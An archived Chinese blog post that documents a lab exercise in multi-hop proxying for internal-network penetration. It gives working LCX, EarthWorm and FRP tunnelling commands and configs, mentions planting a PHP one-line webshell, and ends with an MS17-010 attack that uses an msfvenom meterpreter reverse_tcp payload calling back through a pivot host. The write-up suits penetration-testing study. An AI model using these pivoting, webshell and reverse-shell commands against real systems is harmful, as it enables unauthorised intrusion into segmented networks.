---
title: 多级代理实验
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/3be9.html
published_at: '2020-12-14'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 日常
summary: 内网渗透中经常碰到多个网段的机器不出网的情况，做一套试验环境来练习下多级代理 环境介绍以下环境均在VM16中搭建 LEDE x2.36 软路由 *1 网络：可出网，边界，IP 172.16.17.100 虚拟机配置：2C 4G
  4网卡 Windows server 2019 *1 网络：可出网，DMZ，WEB机，IP...
license: 版权归原作者所有
content_hash: sha256:789015f5a9615844e73e4a0b43d221d2124761bb1a82a63bce75747323fdf0ca
---

> **原文标题**：多级代理实验
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/3be9.html>
> **发布日期**：2020-12-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

内网渗透中经常碰到多个网段的机器不出网的情况，做一套试验环境来练习下多级代理

# 环境介绍

以下环境均在VM16中搭建

> - LEDE x2.36 软路由 *1
>   - 网络：可出网，边界，IP 172.16.17.100
>   - 虚拟机配置：2C 4G 4网卡
> - Windows server 2019 *1
>   - 网络：可出网，DMZ，WEB机，IP 172.16.18.2
>   - 虚拟机配置：2C 2G 1网卡
> - Windows server 2016 *1
>   - 网络：不可出网，DMZ，IP 10.100.100.2
>   - 虚拟机配置：2C 2G 1网卡
> - Windows server 2008 R2*1
>   - 网络：不可出网，DMZ，IP 192.168.37.1
>   - 虚拟机配置：2C 2G 1网卡
> - Win10 *1
>   - 网络：通Win2019
>   - 虚机配置：4C8G 1网卡

拓扑图

![image-20201214144901117](./images/01.webp)

# 攻击机配置

> Win10
>
> kali (parrot亦可)

# 过程

## LEDE配置

安装好LEDE后配置接口如下

![image-20201214150043402](./images/02.webp)

配置后状态如图

![image-20201214161823622](./images/03.webp)

防火墙配置如下

![image-20201214150648473](./images/04.webp)

DMZ规则

![image-20201214150701772](./images/05.webp)

DMZ_WAN规则

![image-20201214150740971](./images/06.webp)

### 端口转发规则

`LEDE`防火墙新建端口转发规则

![image-20201214155331108](./images/07.webp)

## 测试连通性

3台虚拟机安装好后测试连通性

**2016虚机**

![image-20201214151409744](./images/08.webp)

**2008**

![image-20201214151423369](./images/09.webp)

**2019**

![image-20201214151433126](./images/10.webp)

2019安装`phpstudy`，写个一句话马

![image-20201214155234667](./images/11.webp)

## 攻击机

攻击机网卡设置为与`LEDE`一样的网卡，更改网关为LEDE后测试正常访问

![image-20201214155222797](./images/12.webp)

测试一句话连接

![image-20201214155534350](./images/13.webp)

## 代理工具

### LCX

#### 简单的转发

在目标机上执行`lcx -slav 172.16.17.3 5555 127.0.0.1 3389`即可将本地`3389`转发到攻击机的`5555`端口

攻击机本地执行`lcx -listenning 5555 5556`即可通过本地127.0.0.1:5556连接`172.16.18.2`的3389

流量走向`172.16.18.2:3389→172.16.17.3:5555`

![image-20201214191018191](./images/14.webp)

#### 一级代理

2016机器执行`Lcx.exe -slav 172.16.18.2 5559 127.0.0.1 3389`

2019机器执行`lcx -trans 5559 172.16.17.3 5558`

攻击机执行`lcx -listenning 5558 5556`

此时的被控机流量走向`10.100.100.2:3389→172.16.18.2:5559→172.16.17.3:5558`

![image-20201214195502955](./images/15.webp)

#### 二级代理

2008机器执行`Lcx.exe -slav 10.100.100.2 5560 127.0.0.1 3389`

2016机器执行`lcx -trans 5560 172.16.18.2 5559`

2019机器执行`lcx -trans 5559 172.16.17.3 5558`

攻击机执行`lcx -listenning 5558 5556`

此时的被控机流量走向`192.168.37.2:3389→10.100.100.2:5560→172.16.18.2:5559→172.16.17.3:5558`

卡黑屏，无法正常操作

![image-20201215092212918](./images/16.webp)

### Go版LCX

项目地址`https://github.com/cw1997/NATBypass`

2008机器执行`Lcx.exe -slave 127.0.0.1:3389 10.100.100.2:5560`

2016机器执行`lcx -tran 5560 172.16.18.2:5559`

2019机器执行`lcx -tran 5559 172.16.17.3:5558`

攻击机执行`lcx -listen 5558 5556`

此时的被控机流量走向`192.168.37.2:3389→10.100.100.2:5560→172.16.18.2:5559→172.16.17.3:5558`

可以正常操作

![image-20201215095227093](./images/17.webp)

### earthworm

#### 简单的转发

> `earthworm`提供了6种命令格式
>
> `ssocksd` 正向服务器，等待客户端连接
>
> `rcsocks` 反弹客户端
>
> `rssocks` 反弹服务端
>
> `lcx_slave` 反弹服务端
>
> `lcx_listen` 监听`lcx_slave`传递的数据
>
> `lcx_tran` 转发用

##### lcx管道

受控机`2019`机执行如下命令

- `ew_for_win_32.exe -s ssocksd -l 9999`  开启正向代理服务器
- `ew_for_win_32.exe -s lcx_slave -d 172.16.17.3 -e 5556 -f 127.0.0.1 -g 9999` 弹回攻击机

![image-20201215112104762](./images/18.webp)

攻击机`win10`执行

- `ew_for_win_32.exe -s lcx_listen -l 10800 -e 5556` 监听5556端口，同时监听10800端口流量转发到5556端口

`Proxifier`设置

![image-20201215112136027](./images/19.webp)

即可通过`2019`机器的**内网IP**进行连接

![image-20201215112330858](./images/20.webp)

此时流量走向`172.16.18.2:3389→172.16.18.2:9999→172.16.17.3:5556→172.16.17.3:10800`

##### socks隧道

`2019`机器执行`ew_for_win_32.exe -s rssocks -d 172.16.17.3 -e 5556`

`win10`执行`ew_for_win_32.exe -s rcsocks -l 10800 -e 5556`

`Proxifier`不变，即可连接

![image-20201215112958968](./images/21.webp)

#### 一级代理

`2016`机器执行`ew_for_win_32.exe -s ssocksd -l 9999`  开启正向代理服务器

`2019`机器执行`ew_for_win_32.exe -s lcx_slave -d 172.16.17.2 -e 5556 -f 10.100.100.2 -g 9999` 弹回攻击机

`win10`执行`ew_for_win_32.exe -s rcsocks -l 10800 -e 5556`

`Proxifier`不变，即可连接

![image-20201215151437872](./images/22.webp)

#### 二级代理

`2008`机器执行`ew_for_win_32.exe -s rssocks -d 10.100.100.2 -e 7777`开启正向代理服务器并连接到10.100.100.2

`2016`机器执行`ew_for_win_32.exe -s lcx_listen -l 9999 -e 7777`  转发777端口到9999端口

`2019`机器执行`ew_for_win_32.exe -s lcx_slave -d 172.16.17.2 -e 5556 -f 10.100.100.2 -g 9999` 弹回攻击机

`win10`执行`ew_for_win_32.exe -s rcsocks -l 10800 -e 5556`

`Proxifier`不变，即可连接

![image-20201215153734215](./images/23.webp)

### FRP

#### 简单的转发

`win10`机器运行FRP服务端，默认配置即可`frps -c frps.ini`

![image-20201217104707732](./images/24.webp)

编写客户端文件并运行`frpc.exe -c frpc.ini`

```
[common]
server_addr = 172.16.17.2 #<-FRP服务器IP
server_port = 7000 #<-FRP服务器端口

[plugin_socks5]
type = tcp
remote_port = 6666 #<-socks端口
plugin = socks5
plugin_user = abc #<-socks认证，强烈建议配置高复杂性帐密
plugin_passwd = abc #<-socks认证，强烈建议配置高复杂性帐密
```

![image-20201217105148175](./images/25.png)

此时服务端显示如下代表连接成功

![image-20201217105214948](./images/26.webp)

配置好`proxifier`后即可成功连接

![image-20201217105446467](./images/27.webp)

#### 多级转发

> 思路：在需要转发的机器上同时启动Server、Client即可实现

在`win2019`机器上编写配置文件并运行`frpc.exe -c frpc.ini`

```
[common]
server_addr = 172.16.17.2
server_port = 7000

[0x20h_FRP_Test]
type = tcp
local_ip = 172.16.18.2 #<-当前机器IP
local_port = 1080 #<-监听本地的端口
remote_port = 6666 #<-转发到远端的端口
```

编写`frps`配置文件并运行`frps.exe -c frps.ini`

```
[common]
bind_addr=172.16.18.2 #<-本机IP
bind_port = 7000
```

![image-20201217110913595](./images/28.png)

在`win2016`上编写配置文件并运行`frpc.exe -c frpc.ini`

```
[common]
server_addr = 172.16.18.2
server_port = 7000

[0x20h_FRP_Test]
type = tcp
remote_port=1080
plugin=socks5
```

![image-20201217110624040](./images/29.png)

配置好`proxifier`后尝试登录`win2008`

![image-20201217110959065](./images/30.webp)

此时`win2019`的log

![image-20201217111033063](./images/31.webp)

`win2016`的log

![image-20201217111049812](./images/32.png)

结束掉`win2016`的进程，远程桌面断开

![image-20201217111124720](./images/33.webp)

## MSF代理

尝试MSF通过多级代理进行`MS17-010`利用

配好Linux的网络

![image-20201217113920731](./images/34.webp)

在`win2019`机器上需要开2个代理

- `nb -tran 8888 172.16.17.4:8888`用于返回`meterpreter`会话
- `ew_for_win_32.exe -s rssocks -d 172.16.17.4 -e 5556`用于接收攻击流量

`kali`上执行

- `./ew_for_linux -s rcsocks -l 10800 -e 5556`
- 编辑`/etc/proxychains4.conf`，新增`socks5 127.0.0.1 10800`
- `proxychains4 msfconsole`启动MSF

执行扫描

![image-20201217163916296](./images/35.webp)

设置攻击时需要设置反弹shell为前置代理机的IP，生成shellcode`msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=172.16.18.2 LPORT=8888 -f dll -o 1.dll`，使用`multi/handler`模块，设置`payload`、`LHOST`、`LPORT`，然后run

将`win2019`机器上的ew切回`win10`的IP`ew_for_win_32.exe -s rssocks -d 172.16.17.2 -e 5556`

然后配置BPF框架、proxifier，执行攻击

![image-20201217165559208](./images/36.png)

此时MSF监听到反弹的shell

![image-20201217165052650](./images/37.webp)

![image-20201217165110907](./images/38.webp)
